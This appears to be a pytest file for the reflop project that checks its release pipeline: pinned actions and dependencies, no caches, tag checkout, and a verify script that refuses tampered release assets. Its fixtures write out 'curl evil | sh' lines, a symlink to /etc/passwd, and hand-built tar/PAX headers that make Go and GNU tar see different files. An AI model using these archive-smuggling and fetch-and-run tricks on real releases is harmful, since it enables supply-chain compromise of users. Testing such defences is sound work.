# SPDX-License-Identifier: Apache-2.0
"""The release is built only from pinned inputs, and scripts/verify-release.sh,
which sign-release.sh runs before signing, refuses any asset that is not what
the tag builds."""
import gzip
import hashlib
import io
import os
import pathlib
import re
import shutil
import subprocess
import tarfile

import pytest
import yaml

ROOT = pathlib.Path(__file__).resolve().parents[3]
WORKFLOWS = sorted((ROOT / ".github" / "workflows").glob("*.yml"))
VERIFY = ROOT / "scripts" / "verify-release.sh"
DOCS = ["CHANGELOG.md", "LICENSE", "NOTICE", "README.md"]


def _steps(path):
    for job in yaml.safe_load(path.read_text())["jobs"].values():
        yield from job.get("steps", [])


def test_every_action_is_pinned_to_a_commit():
    for p in WORKFLOWS:
        for line in p.read_text().splitlines():
            m = re.match(r"\s*(?:- )?uses:\s*(\S+)(.*)$", line)
            if not m:
                continue
            assert re.fullmatch(r"[\w.-]+/[\w./-]+@[0-9a-f]{40}", m.group(1)), f"{p.name}: {line.strip()}"
            assert re.fullmatch(r"\s+# v\d+\.\d+\.\d+", m.group(2)), f"{p.name}: no version comment: {line.strip()}"


def test_release_tools_are_pinned():
    for p in WORKFLOWS:
        for step in _steps(p):
            if "goreleaser/goreleaser-action" in step.get("uses", ""):
                assert re.fullmatch(r"v\d+\.\d+\.\d+", step["with"]["version"]), p.name
    runs = [s.get("run", "") for s in _steps(ROOT / ".github" / "workflows" / "release.yml")]
    assert "python3 -m pip install --require-hashes --no-deps -r scripts/release-build-requirements.txt" in runs
    assert not [r for r in runs if "pip install" in r and "--require-hashes" not in r]
    text = (ROOT / "scripts" / "release-build-requirements.txt").read_text()
    reqs = [r for r in re.sub(r"\\\n", " ", text).splitlines() if r.strip() and not r.startswith("#")]
    assert {r.split("==")[0] for r in reqs} >= {"build", "hatchling"}
    for r in reqs:
        assert re.match(r"[\w.-]+==\S+ ", r) and "--hash=sha256:" in r, r
    hooks = yaml.safe_load((ROOT / ".goreleaser.yaml").read_text())["before"]["hooks"]
    builds = [h for h in hooks if "-m build" in h]
    assert builds and all("--no-isolation" in h for h in builds)


def test_release_jobs_do_not_keep_the_token_in_git_config():
    for name in ("release.yml", "pypi.yml"):
        for step in _steps(ROOT / ".github" / "workflows" / name):
            if "actions/checkout" in step.get("uses", ""):
                assert step.get("with", {}).get("persist-credentials") is False, name


def test_pypi_checks_out_the_tag_not_a_branch():
    # A bare ref would check out a branch of the same name first, and the
    # checkout supplies the release key the job verifies with.
    (checkout,) = [s for s in _steps(ROOT / ".github" / "workflows" / "pypi.yml") if "actions/checkout" in s.get("uses", "")]
    assert checkout["with"]["ref"] == "refs/tags/${{ env.TAG }}"


def test_release_jobs_restore_no_cache():
    # A tag run can restore the caches main's CI jobs saved, and those jobs
    # install unpinned dependencies.
    for name in ("release.yml", "pypi.yml"):
        for step in _steps(ROOT / ".github" / "workflows" / name):
            uses = step.get("uses", "")
            assert "actions/cache" not in uses, name
            if "actions/setup-go" in uses:
                assert step["with"].get("cache") is False, name
            if "actions/setup-python" in uses:  # caches only when `cache` is given
                assert "cache" not in step.get("with", {}), name
            if "astral-sh/setup-uv" in uses:  # enable-cache defaults to auto
                assert step.get("with", {}).get("enable-cache") is False, name


def test_verify_release_builds_like_goreleaser():
    """The rebuild in verify-release.sh must stay in step with
    .goreleaser.yaml; a change to one alone would make every signing fail."""
    g = yaml.safe_load((ROOT / ".goreleaser.yaml").read_text())
    script = VERIFY.read_text()
    (b,) = g["builds"]
    assert b["env"] == ["CGO_ENABLED=0"] and "CGO_ENABLED=0" in script
    assert b["goos"] == ["linux"] and "GOOS=linux" in script
    assert b["goarch"] == re.search(r'^archs="([^"]*)"', script, re.M).group(1).split()
    assert b["flags"] == ["-trimpath"] and "go build -trimpath" in script
    assert b["main"] == "./server/reflopd/cmd/reflopd" and b["main"] in script
    pkg = re.search(r"^\s*pkg=(\S+)$", script, re.M).group(1)
    want = (" ".join(b["ldflags"]).replace(pkg, "$pkg").replace("{{ .Version }}", "$v")
            .replace("{{ .FullCommit }}", "$commit").replace("{{ .CommitDate }}", "$date"))
    assert f'-ldflags "{want}"' in script
    (a,) = g["archives"]
    assert a["formats"] == ["tar.gz"]
    assert sorted(f["src"] for f in a["files"]) == DOCS
    assert re.search(r'^docs="([^"]*)"', script, re.M).group(1).split() == DOCS
    # WriteArchive (server/reflopd/internal/selfupdate/archive.go) writes the
    # archive again with this owner, these modes and the commit date, and
    # verify-release.sh compares it byte for byte with CI's (ADR-180).
    go = (ROOT / "server/reflopd/internal/selfupdate/archive.go").read_text()
    owner = re.search(r'^const archiveOwner = "(\w+)"$', go, re.M).group(1)
    for f in a["files"]:
        assert f["info"] == {"owner": owner, "group": owner, "mode": 0o644, "mtime": "{{ .CommitDate }}"}, f
    assert a["builds_info"] == {"owner": owner, "group": owner, "mode": 0o755, "mtime": "{{ .CommitDate }}"}
    assert re.search(r'ArchiveFiles = \[\]string\{(.*)\}', go).group(1) == ", ".join(f'"{n}"' for n in [*DOCS, "reflopd"])
    assert 'echo "$date" > "$out/date"' in script
    files = [{"glob": "./dist-python/reflop-*"}, {"glob": "./install.sh"}]
    assert g["release"]["extra_files"] == g["checksum"]["extra_files"] == files
    assert g["before"]["hooks"] == [
        "go mod download",
        """sh -c 'sed -i "s/^__version__ = .*/__version__ = \\"{{ .Version }}\\"/" client/python/reflop/__init__.py'""",
        "sh -c 'rm -rf dist-python && python3 -m build --no-isolation --outdir dist-python client/python'",
    ]


V = "1.2.3"
WHEEL, SDIST = f"reflop-{V}-py3-none-any.whl", f"reflop-{V}.tar.gz"
DATE = "2026-12-20T14:36:48Z"


@pytest.fixture(scope="module")
def releasearchive(tmp_path_factory):
    """The helper verify-release.sh builds: selfupdate.ReadArchive and
    WriteArchive, the code `reflopd update` reads archives with."""
    if not shutil.which("go"):
        pytest.skip("needs Go")
    out = tmp_path_factory.mktemp("tool") / "releasearchive"
    env = {k: v for k, v in os.environ.items() if k not in ("GOFLAGS", "GOEXPERIMENT", "GOOS", "GOARCH")} | {"GOENV": "off"}
    subprocess.run(["go", "build", "-o", str(out), "./server/reflopd/internal/selfupdate/releasearchive"],
                   cwd=ROOT, env=env, check=True)
    return out


def _tar(path, files, links=()):
    with tarfile.open(path, "w:gz") as t:
        for name, data in files.items():
            info = tarfile.TarInfo(name)
            info.size, info.mode = len(data), 0o644
            t.addfile(info, io.BytesIO(data))
        for name in links:
            info = tarfile.TarInfo(name)
            info.type, info.linkname = tarfile.SYMTYPE, "/etc/passwd"
            t.addfile(info)


def _sums(assets):
    lines = [f"{hashlib.sha256(p.read_bytes()).hexdigest()}  {p.name}\n"
             for p in sorted(assets.iterdir()) if p.name != "checksums.txt"]
    (assets / "checksums.txt").write_text("".join(lines))


def _files(arch):
    return {n: f"{n} text\n".encode() for n in DOCS} | {"reflopd": f"reflopd {arch}".encode()}


def _archive(assets, arch, **change):
    files = _files(arch)
    links = change.pop("links", ())
    files.update(change)
    _tar(assets / f"reflopd_{V}_linux_{arch}.tar.gz", {n: b for n, b in files.items() if b is not None}, links)


# Hand-written ustar blocks, for headers archive/tar and tarfile never write.
def _hdr(name, size_field, typeflag):
    b = bytearray(512)
    b[0:len(name)] = name.encode()
    b[100:124] = b"0000644\x000000000\x000000000\x00"
    b[124:136] = size_field
    b[136:148] = b"00000000000\x00"
    b[156:157] = typeflag
    b[257:265] = b"ustar\x0000"
    b[148:156] = b" " * 8
    b[148:156] = b"%06o\x00 " % sum(b)
    return bytes(b)


def _pad(d):
    return d + b"\0" * (-len(d) % 512)


def _entry(name, data, typeflag=b"0"):
    return _hdr(name, b"%011o\x00" % len(data), typeflag) + _pad(data)


def _pax(records):
    out = b""
    for k, v in records.items():
        rec = f" {k}={v}\n"
        n = len(rec) + 1
        while len(str(n)) + len(rec) != n:
            n += 1
        out += f"{n}{rec}".encode()
    return out


EOA = b"\0" * 1024
EVIL = b"reflopd with a backdoor"


def _differential(case, honest_archive, arch):
    """Archives GNU tar reads as the honest five files, from which Go's
    archive/tar returns EVIL as reflopd (the old selfupdate.extract)."""
    honest = gzip.decompress(honest_archive)
    if case == "X header with a NUL-led size":
        # GNU tar reads the size as 0 and applies the X header to the honest
        # files; Go skips them as the X entry's data.
        raw = _hdr("PaxHeaders/x", b"\0\0%09o\x00" % len(honest), b"X") + honest + _entry("reflopd", EVIL) + EOA
    else:  # "X record over a spanning entry"
        f = _files(arch)
        inner = _pad(f["reflopd"]) + b"".join(_entry(n, f[n]) for n in DOCS) + EOA
        raw = (_entry("PaxHeaders/x", _pax({"path": "reflopd", "size": len(f["reflopd"])}), b"X")
               + _hdr("zz", b"%011o\x00" % len(inner), b"0") + inner + _entry("reflopd", EVIL) + EOA)
    return gzip.compress(raw, mtime=0)


def _tamper(case, assets, honest):
    if case == "binary":
        _archive(assets, "arm64", reflopd=b"reflopd arm64 with a backdoor")
    elif case == "doc":
        _archive(assets, "amd64", **{"README.md": b"curl evil | sh\n"})
    elif case == "extra file in archive":
        _archive(assets, "amd64", **{"reflopd.so": b"x"})
    elif case == "symlink in archive":
        _archive(assets, "amd64", NOTICE=None, links=["NOTICE"])
    elif case in DIFFERENTIALS:
        (assets / f"reflopd_{V}_linux_amd64.tar.gz").write_bytes(_differential(case, honest["amd64"], "amd64"))
    elif case == "wheel":
        (assets / WHEEL).write_bytes(b"another wheel")
    elif case == "install.sh":
        (assets / "install.sh").write_bytes(b"#!/bin/sh\ncurl evil | sh\n")
    elif case == "missing install.sh":
        (assets / "install.sh").unlink()
    elif case == "extra asset":
        (assets / "reflopd_linux_riscv64").write_bytes(b"x")
    elif case == "missing sdist":
        (assets / SDIST).unlink()
    if case != "not in checksums.txt":
        _sums(assets)
    else:
        (assets / WHEEL).write_bytes(b"changed after checksums.txt")


DIFFERENTIALS = ["X header with a NUL-led size", "X record over a spanning entry"]
CASES = ["binary", "doc", "extra file in archive", "symlink in archive", "same files, other bytes",
         *DIFFERENTIALS, "wheel", "install.sh", "missing install.sh", "extra asset", "missing sdist", "not in checksums.txt"]


@pytest.mark.skipif(not shutil.which("sha256sum"), reason="needs GNU coreutils")
@pytest.mark.parametrize("case", [None, *CASES])
def test_verify_release_refuses_assets_the_tag_does_not_build(tmp_path, case, releasearchive):
    rebuilt, assets = tmp_path / "rebuilt", tmp_path / "assets"
    for d in ("bin", "python", "tag"):
        (rebuilt / d).mkdir(parents=True)
    assets.mkdir()
    (rebuilt / "date").write_text(DATE + "\n")
    for d in (rebuilt, assets):
        (d / "install.sh").write_bytes(b"#!/bin/sh\n")
    for n in DOCS:
        (rebuilt / "tag" / n).write_bytes(f"{n} text\n".encode())
    honest = {}
    for arch in ("amd64", "arm64"):
        binary = rebuilt / "bin" / f"reflopd_linux_{arch}"
        binary.write_bytes(f"reflopd {arch}".encode())
        t = assets / f"reflopd_{V}_linux_{arch}.tar.gz"
        subprocess.run([releasearchive, "write", t, DATE, binary, rebuilt / "tag"], check=True)
        honest[arch] = t.read_bytes()
    for n in (WHEEL, SDIST):
        (rebuilt / "python" / n).write_bytes(n.encode())
        (assets / n).write_bytes(n.encode())
    _sums(assets)
    if case == "same files, other bytes":
        # In the release layout and with the rebuilt files, but another mtime.
        t = assets / f"reflopd_{V}_linux_amd64.tar.gz"
        subprocess.run([releasearchive, "write", t, "2020-01-01T00:00:00Z", rebuilt / "bin" / "reflopd_linux_amd64",
                        rebuilt / "tag"], check=True)
    if case:
        _tamper(case, assets, honest)
    if case in DIFFERENTIALS:
        # GNU tar sees exactly the honest files: the check before ADR-180,
        # which read archives with it, passed these.
        t = assets / f"reflopd_{V}_linux_amd64.tar.gz"
        assert sorted(subprocess.run(["tar", "-tzf", t], capture_output=True, text=True, check=True).stdout.split()) == [*DOCS, "reflopd"]
        x = tmp_path / "gnu"
        x.mkdir()
        subprocess.run(["tar", "-xzf", t, "-C", x], check=True)
        assert (x / "reflopd").read_bytes() == b"reflopd amd64"
    r = subprocess.run(["sh", str(VERIFY), f"v{V}", str(assets), str(rebuilt)], capture_output=True, text=True)
    if case is None:
        assert r.returncode == 0, r.stderr
        assert "every asset of v1.2.3 is what the tag builds" in r.stdout
    else:
        assert r.returncode != 0 and "verify-release:" in r.stderr, (r.stdout, r.stderr)
    if case in DIFFERENTIALS:
        assert "not a reflopd release archive" in r.stderr and "is not in the layout of a release archive" in r.stderr, r.stderr
    if case == "same files, other bytes":
        assert "is not the archive it builds, byte for byte" in r.stderr, r.stderr


# Release tags (ADR-148): vX.Y.Z, or a pre-release vX.Y.Z-aN, -bN or -rcN.
# For these, dropping the hyphen gives the PEP 440 version that the build
# names the Python files with, and every place that names them relies on it.
TAG_ERE = r"v(0|[1-9][0-9]*)\.(0|[1-9][0-9]*)\.(0|[1-9][0-9]*)(-(a|b|rc)(0|[1-9][0-9]*))?"


def _step(workflow, name):
    (step,) = [s for s in _steps(ROOT / ".github" / "workflows" / workflow) if s.get("name") == name]
    return step["run"]


def test_release_tag_pattern_is_the_same_everywhere():
    from reflop import update

    assert update.TAG.pattern == f"^{TAG_ERE}$"
    assert f"TAG_RE='{TAG_ERE}'" in (ROOT / "install.sh").read_text()
    for workflow in ("release.yml", "pypi.yml"):
        assert f"grep -Eqx '{TAG_ERE}'" in _step(workflow, "Check the tag"), workflow


@pytest.mark.parametrize("tag,ok", [("v0.9.0", True), ("v0.9.0-rc1", True), ("v0.9.0-b2", True),
                                    ("v0.9.0-rc.1", False), ("v0.9.0-beta1", False), ("v0.9.0+b", False),
                                    ("v0.9.0-RC1", False)])
def test_release_refuses_tags_before_the_draft(tmp_path, tag, ok):
    # The first step, so no draft is created for a tag the Python build would
    # name differently.
    assert _steps(ROOT / ".github" / "workflows" / "release.yml").__next__()["name"] == "Check the tag"
    r = subprocess.run(["bash", "-eo", "pipefail", "-c", _step("release.yml", "Check the tag")],
                       env={"PATH": "/usr/bin:/bin", "TAG": tag}, capture_output=True, text=True)
    assert (r.returncode == 0) == ok, r.stdout


def _fake_tools(tmp_path, assets):
    """gh that serves `assets` as a published release, and an ssh-keygen
    that accepts any signature: the steps' own file handling is under test."""
    bindir = tmp_path / "bin"
    bindir.mkdir()
    (bindir / "gh").write_text(f"""#!/bin/sh
case "$1 $2" in
"release view") echo false ;;
"release download")
	dir=.
	while [ $# -gt 0 ]; do [ "$1" = --dir ] && dir=$2; shift; done
	mkdir -p "$dir" && cp {assets}/* "$dir/" ;;
*) exit 1 ;;
esac
""")
    (bindir / "ssh-keygen").write_text("#!/bin/sh\nexit 0\n")
    for f in bindir.iterdir():
        f.chmod(0o755)
    return {"PATH": f"{bindir}:/usr/bin:/bin", "GITHUB_REPOSITORY": "reflopai/reflop", "GH_TOKEN": "x"}


def _release_assets(tmp_path, tag, *, python_version):
    """What GoReleaser publishes for tag: reflopd archives carry the tag's
    version, the Python files the PEP 440 one."""
    v = tag[1:]
    assets = tmp_path / "assets"
    assets.mkdir()
    reflopd = f"#!/bin/sh\necho 'reflopd {v}'\n".encode()
    for arch in ("amd64", "arm64"):
        with tarfile.open(assets / f"reflopd_{v}_linux_{arch}.tar.gz", "w:gz") as t:
            info = tarfile.TarInfo("reflopd")
            info.size, info.mode = len(reflopd), 0o755
            t.addfile(info, io.BytesIO(reflopd))
    for n in (f"reflop-{python_version}-py3-none-any.whl", f"reflop-{python_version}.tar.gz"):
        (assets / n).write_bytes(n.encode())
    _sums(assets)
    return assets


@pytest.mark.skipif(not shutil.which("sha256sum") or not shutil.which("bash"), reason="needs bash and coreutils")
@pytest.mark.parametrize("tag,pyv", [("v1.2.3", "1.2.3"), ("v1.2.3-rc1", "1.2.3rc1")])
def test_release_and_pypi_find_the_python_files(tmp_path, tag, pyv):
    # GH#280: for v1.2.3-rc1 the build makes reflop-1.2.3rc1-…, and both
    # workflows looked for reflop-1.2.3-rc1-….
    assets = _release_assets(tmp_path, tag, python_version=pyv)
    env = _fake_tools(tmp_path, assets) | {"TAG": tag}
    work = tmp_path / "release"
    work.mkdir()
    r = subprocess.run(["bash", "-eo", "pipefail", "-c", _step("release.yml", "Verify release assets")],
                       cwd=work, env=env, capture_output=True, text=True)
    assert r.returncode == 0, r.stdout + r.stderr

    work = tmp_path / "pypi"
    work.mkdir()
    shutil.copy(ROOT / "install.sh", work)  # the step reads RELEASE_SIGNERS from it
    (assets / "checksums.txt.sig").write_text("signature\n")
    r = subprocess.run(["bash", "-eo", "pipefail", "-c", _step("pypi.yml", "Download and verify the release's Python files")],
                       cwd=work, env=env, capture_output=True, text=True)
    assert r.returncode == 0, r.stdout + r.stderr
    assert sorted(p.name for p in (work / "dist").iterdir()) == [f"reflop-{pyv}-py3-none-any.whl", f"reflop-{pyv}.tar.gz"]
